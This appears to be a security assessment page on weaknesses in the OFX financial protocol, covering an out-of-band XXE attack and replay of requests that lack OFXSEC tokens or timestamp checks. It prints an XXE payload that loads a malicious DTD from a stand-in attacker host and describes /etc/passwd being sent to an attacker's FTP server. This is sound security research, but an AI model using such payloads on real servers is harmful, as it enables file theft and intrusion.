
 This page covers risks that are relatively unique to the standard, where it deviates from typical appsec vulnerabilities. XXE is still mentioned to reinforce the message that it has much in common with regular XML even though people insist its rather different.

##  XXE

The following request was used to prompt the vulnerable server into loading the malicious DTD file: 
`<!DOCTYPE a [<!ENTITY % asd SYSTEM "http://your.command.box/ftp.dtd"> %asd; %rrr;]>`
![](https://i.imgur.com/7hsJzSP.png)

The server then downloaded and processed the malicious DTD file:
![](https://i.imgur.com/oKBo9ni.png)

The file content"
![](https://i.imgur.com/8BWPXuG.png)

After the XML parser processed the malicious file it sent the content of /etc/passwd to the attacker controlled FTP server:

![](https://i.imgur.com/UW385k6.png)


## Replay Attack and Bruteforce

The OFX protocol does support authorization mechanisms designed to prevent replay attacks, this would appear as an <OFXSEC> type 1 </OFSEC>  tag within a request. This is rarely implemented. 

This shows the makeup of a valid OFX request. Note the lack of a vlid session token, nonce or `<OFXSEC>` tag. Note that 'DTClient' Parameter, which  has an old, reused timestamp. The formatting is correct, but the time is not. 

![](https://i.imgur.com/7hsJzSP.png)
The tag has also been used in a static manner for the entire test.  Typically, these can be reused indefinitely. 

![](https://i.imgur.com/kKe1WrR.png)

DTCLIENT is the date/time stamp generated from the client for the current request.  However there is no validation other than the value is a valid format accepted by OFX.

If an `OFXSEC `tag were present, they would be represented  as a valid session token, or an OFX `<tag>`  listed  as either of the following:

 `'<OFXSEC>TYPE1' OR <OFXSEC>NONE'.`

_“The goal of the Type 1 protocol is to protect the user password all the way to the destination OFX server. In the absence of client certificates, this password is the primary vehicle for client authentication and is therefore worthy of special consideration.”_

Without these protections, OFX is particularly exposed, as the standard is designed to allow for ‘batch’ transmissions of data, meaning that authentication and application data is exchanged in one message.  If an attack captures the batch transmission, the attacker can fraudulently or maliciously misuse the single captured request over and over. 

